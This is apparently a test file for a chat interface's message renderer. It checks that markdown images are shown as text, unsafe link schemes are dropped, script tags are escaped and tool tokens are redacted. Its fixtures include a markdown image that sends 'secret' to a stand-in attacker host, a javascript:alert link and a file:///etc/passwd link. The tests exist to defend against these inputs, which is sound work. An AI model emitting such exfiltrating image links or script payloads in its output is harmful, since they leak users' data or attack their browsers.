import { fireEvent, render, screen } from '@testing-library/react'
import { describe, expect, it, vi } from 'vitest'
import ThreadView from './ThreadView'
import { ToolStepRow } from './ToolStepList'

const show = (text: string) => render(<ThreadView entries={[{ key: 'a', kind: 'assistant', text }]} working={false} />)

describe('ThreadView markdown safety', () => {
  it('rendersAnImageAsTextWithNoImgElementAndNoRequest', () => {
    const fetchSpy = vi.spyOn(globalThis, 'fetch')
    const { container } = show('Look ![chart](https://attacker.example/?d=secret) and <img src="https://attacker.example/x">')

    expect(container.querySelector('img')).toBeNull()
    expect(screen.getByText(/\[image: chart \(https:\/\/attacker\.example\/\?d=secret\)\]/)).toBeInTheDocument()
    expect(fetchSpy).not.toHaveBeenCalled()
    fetchSpy.mockRestore()
  })

  it.each(['javascript:alert(1)', 'data:text/html;base64,AAAA', 'vbscript:x', 'file:///etc/passwd'])('doesNotMakeA%sLink', (href) => {
    const { container } = show(`[click me](${href})`)

    expect(container.querySelector('a')).toBeNull()
    expect(screen.getByText('click me')).toBeInTheDocument()
  })

  it('opensHttpsLinksInANewTabWithoutLeakingTheOpener', () => {
    show('[docs](https://example.com/a)')

    const link = screen.getByRole('link', { name: 'docs' })
    expect(link).toHaveAttribute('href', 'https://example.com/a')
    expect(link).toHaveAttribute('target', '_blank')
    expect(link).toHaveAttribute('rel', 'noopener noreferrer nofollow')
  })

  it('allowsMailtoAndKeepsRawHtmlEscaped', () => {
    const { container } = show('[mail](mailto:a@b.c) <script>alert(1)</script>')

    expect(screen.getByRole('link', { name: 'mail' })).toHaveAttribute('href', 'mailto:a@b.c')
    expect(container.querySelector('script')).toBeNull()
  })

  it('doesNotShowCopiedWhenClipboardApiIsUnavailable', async () => {
    const original = Object.getOwnPropertyDescriptor(navigator, 'clipboard')
    Object.defineProperty(navigator, 'clipboard', { value: undefined, configurable: true })

    try {
      show('Hello world')
      fireEvent.click(screen.getByRole('button', { name: 'Copy response' }))
      await Promise.resolve()

      expect(screen.queryByText('Copied')).toBeNull()
      expect(screen.getByText('Copy')).toBeInTheDocument()
    } finally {
      if (original) Object.defineProperty(navigator, 'clipboard', original)
    }
  })

  it('redactsPlanTokenInBothToolArgumentsAndOutput', () => {
    render(
      <ToolStepRow
        now={Date.now()}
        entry={{
          key: 't1',
          kind: 'tool',
          name: 'squid_plan_deploy',
          status: 'ok',
          argumentsJson: '{"token":"secret-arg-token","releaseId":2}',
          preview: '{"token":"sqp1.secret-output-token","risk":"High"}\nNext step: call squid_apply_plan',
        }}
      />,
    )

    const text = screen.getByTestId('tool-row').textContent ?? ''
    expect(text).not.toContain('secret-arg-token')
    expect(text).not.toContain('sqp1.secret-output-token')
    expect(text).toContain('[redacted]')
    expect(text).toContain('Next step: call squid_apply_plan')
  })
})
